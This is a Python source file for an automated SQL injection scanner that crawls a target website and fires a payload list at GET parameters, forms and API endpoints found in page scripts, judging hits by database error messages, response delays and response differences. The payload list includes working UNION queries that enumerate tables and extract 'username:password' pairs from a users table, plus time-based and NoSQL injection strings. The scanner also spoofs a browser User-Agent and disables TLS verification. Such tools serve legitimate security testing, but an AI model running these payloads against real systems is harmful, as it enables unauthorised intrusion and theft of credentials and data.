import sys
import json
import os
import time
import re
import requests
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
from crawler import SiteCrawler
import time as time_module

SQLI_PAYLOADS = [
    "'", 
    "\"", 
    "' OR '1'='1", 
    "\" OR \"1\"=\"1", 
    "' OR 1=1--", 
    "\" OR 1=1--", 
    "OR 1=1", 
    "' OR ''='", 
    "\" OR \"\"=\"", 
    
    "1' ORDER BY 1--+", 
    "1' ORDER BY 10--+",
    "1' UNION SELECT 1,2,3--+",
    "1' UNION SELECT null,table_name,null FROM information_schema.tables--",
    "1' UNION SELECT null,column_name,null FROM information_schema.columns WHERE table_name='users'--",
    "1' UNION SELECT null,concat(username,':',password),null FROM users--",
    
    "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    "1' WAITFOR DELAY '0:0:5'--",
    
    "1' AND 1=1--",
    "1' AND 1=2--",
    
    "1 AND 1=CONVERT(int, @@version)--",
    
    '{"$gt": ""}', 
    '{"$ne": null}' 
]

ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_.*",
    r"unclosed quotation mark after the character string",
    r"quoted string not properly terminated",
    r"SQL Server.*Driver.*",
    r"ODBC Driver.*",
    r"ORA-[0-9]{4,5}",
    r"PostgreSQL.*ERROR",
    r"Warning.*pg_.*",
    r"Microsoft Access Driver.*error",
    r"Syntax error.*in query expression",
    r"Unclosed quotation mark",
    r"Microsoft OLE DB Provider for SQL Server",
    r"Invalid SQL statement",
    r"SQL command not properly ended",
    r"Warning.*oci_.*",
    r"SQLite.Exception",
    r"System.Data.SQLite.SQLiteException",
    r"NoSQL injection vulnerability",
    r"MongoDB.*error"
]

class SQLIScanner:
    def __init__(self, target_url):
        self.target_url = target_url
        self.results = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive'
        })
        self.session.verify = False
        self.requests_made = 0
        self.start_time = time_module.time()
        self.baseline_responses = {} 

    def is_vulnerable(self, response, original_response=None, response_time=0):
        self.requests_made += 1
        
    
        content = response.text.lower()
        for pattern in ERROR_PATTERNS:
            if re.search(pattern, content, re.I):
                return True
        
        if response_time > 5: 
            return True
            
        if original_response:
            if len(response.text) != len(original_response.text):
                return True
            if response.status_code != original_response.status_code:
                return True
            if "login" in original_response.text.lower() and "login" not in response.text.lower():
                return True
                
        return False

    def get_baseline_response(self, url):
        """Get baseline response for differential analysis"""
        if url not in self.baseline_responses:
            try:
                response = self.session.get(url, timeout=10)
                self.baseline_responses[url] = response
            except:
                self.baseline_responses[url] = None
        return self.baseline_responses.get(url)

    def test_get_parameters(self, url):
        parsed = urlparse(url)
        queries = parsed.query.split('&')
        if not queries or queries[0] == '':
            return False
        
        vulnerable = False
        baseline_response = self.get_baseline_response(url.split('?')[0])
        
        for param in queries:
            name, value = param.split('=', 1) if '=' in param else (param, '')
            for payload in SQLI_PAYLOADS:
                test_url = url.replace(f"{name}={value}", f"{name}={value}{payload}")
                try:
                    start_time = time_module.time()
                    response = self.session.get(test_url, timeout=15)
                    response_time = time_module.time() - start_time
                    
                    if self.is_vulnerable(response, baseline_response, response_time):
                        vulnerable = True
                        self.results.append({
                            'url': test_url,
                            'method': 'GET',
                            'parameter': name,
                            'payload': payload,
                            'description': f"SQL injection vulnerability found in GET parameter '{name}'",
                            'evidence': self.get_evidence(response, baseline_response, response_time)
                        })
                        print(f"SQL Injection found in GET parameter '{name}' with payload: {payload}")
                        break
                except Exception as e:
                    print(f"Error testing GET parameter {name}: {str(e)}")
        
        return vulnerable

    def test_post_form(self, form, url):
        form_method = form.get('method', 'GET').upper()
        form_action = form.get('action', '')
        form_url = urljoin(url, form_action) if form_action else url
        inputs = form.find_all(['input', 'textarea'])
        
        if not inputs:
            return False
        
        vulnerable = False
        test_data = {}
        baseline_response = None
        
        try:
            baseline_response = self.session.get(form_url, timeout=10)
        except:
            pass
        
        for inp in inputs:
            name = inp.get('name')
            if not name:
                continue
            value = inp.get('value', '') or '1'
            test_data[name] = value
        
        for param in test_data.keys():
            for payload in SQLI_PAYLOADS:
                try:
                    modified_data = test_data.copy()
                    modified_data[param] += payload
                    
                    headers = {}
                    if form.get('enctype') == 'application/json':
                        headers['Content-Type'] = 'application/json'
                        modified_data = json.dumps(modified_data)
                    
                    start_time = time_module.time()
                    response = self.session.post(form_url, data=modified_data, headers=headers, timeout=15)
                    response_time = time_module.time() - start_time
                    
                    if self.is_vulnerable(response, baseline_response, response_time):
                        vulnerable = True
                        self.results.append({
                            'url': form_url,
                            'method': 'POST',
                            'parameter': param,
                            'payload': payload,
                            'description': f"SQL injection vulnerability found in POST parameter '{param}'",
                            'evidence': self.get_evidence(response, baseline_response, response_time)
                        })
                        print(f"SQL Injection found in POST parameter '{param}' with payload: {payload}")
                        break
                except Exception as e:
                    print(f"Error testing POST parameter {param}: {str(e)}")
        
        return vulnerable

    def get_evidence(self, response, baseline_response=None, response_time=0):
        """Collect evidence of vulnerability"""
        evidence = {
            'status_code': response.status_code,
            'response_time': response_time,
            'response_length': len(response.text)
        }
        
        if baseline_response:
            evidence['baseline_status'] = baseline_response.status_code
            evidence['baseline_length'] = len(baseline_response.text)
            
        content = response.text.lower()
        for pattern in ERROR_PATTERNS:
            if re.search(pattern, content, re.I):
                evidence['error_pattern'] = pattern
                break
                
        return evidence

    def scan_page(self, url):
        try:
            print(f"Scanning URL for SQLi: {url}")
            
            self.test_get_parameters(url)
            
            response = self.session.get(url, timeout=10)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            for form in soup.find_all('form'):
                self.test_post_form(form, url)
                
            for script in soup.find_all('script'):
                if 'fetch(' in script.text or 'axios(' in script.text:
                    self.test_api_endpoints(script.text, url)

        except Exception as e:
            print(f"Error scanning {url} for SQLi: {str(e)}")

    def test_api_endpoints(self, script_content, base_url):
        """Test potential API endpoints found in JavaScript"""
        api_patterns = [
            r'fetch\(["\'](.+?)["\']',
            r'axios\.get\(["\'](.+?)["\']',
            r'axios\.post\(["\'](.+?)["\']',
            r'\.ajax\([\s\S]*?url:\s*["\'](.+?)["\']'
        ]
        
        found_endpoints = set()
        
        for pattern in api_patterns:
            matches = re.findall(pattern, script_content)
            for match in matches:
                if not match.startswith(('http://', 'https://')):
                    match = urljoin(base_url, match)
                found_endpoints.add(match)
                
        for endpoint in found_endpoints:
            print(f"Testing API endpoint: {endpoint}")
            self.test_get_parameters(endpoint)
            
            try:
                test_data = {"test": "1' OR 1=1--"}
                headers = {'Content-Type': 'application/json'}
                response = self.session.post(endpoint, json=test_data, headers=headers, timeout=10)
                if self.is_vulnerable(response):
                    self.results.append({
                        'url': endpoint,
                        'method': 'POST',
                        'parameter': 'JSON body',
                        'payload': test_data['test'],
                        'description': "SQL injection vulnerability found in API endpoint",
                        'evidence': self.get_evidence(response)
                    })
            except Exception as e:
                print(f"Error testing API endpoint {endpoint}: {str(e)}")

    def generate_report(self):
        report_id = f"sqli_{int(time.time())}"
        scan_duration = time_module.time() - self.start_time
        
        report_data = {
            'scan_id': report_id,
            'target_url': self.target_url,
            'timestamp': time.time(),
            'vulnerabilities': self.results,
            'scan_type': 'SQL Injection',
            'summary': {
                'total_pages_scanned': len(self.baseline_responses),
                'vulnerable_parameters': len(self.results),
                'payloads_tested': len(SQLI_PAYLOADS),
                'requests_made': self.requests_made,
                'scan_duration': round(scan_duration, 2),
                'detection_methods': [
                    'Error-based detection',
                    'Time-based detection',
                    'Differential analysis',
                    'Boolean-based blind'
                ]
            }
        }
        
        os.makedirs('reports', exist_ok=True)
        report_path = os.path.join('reports', f'{report_id}.json')
        
        with open(report_path, 'w') as f:
            json.dump(report_data, f, indent=2)
        
        print(f"REPORT_GENERATED:{report_id}")
        return report_id

def main(target_url):
    print(f"Starting SQL injection scan for {target_url}")
    
    crawler = SiteCrawler(target_url)
    crawler.crawl(target_url, depth=2)
    
    scanner = SQLIScanner(target_url)
    for url in crawler.links:
        scanner.scan_page(url)
    
    report_id = scanner.generate_report()
    return report_id

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python sqli.py <target_url>")
        sys.exit(1)
    main(sys.argv[1])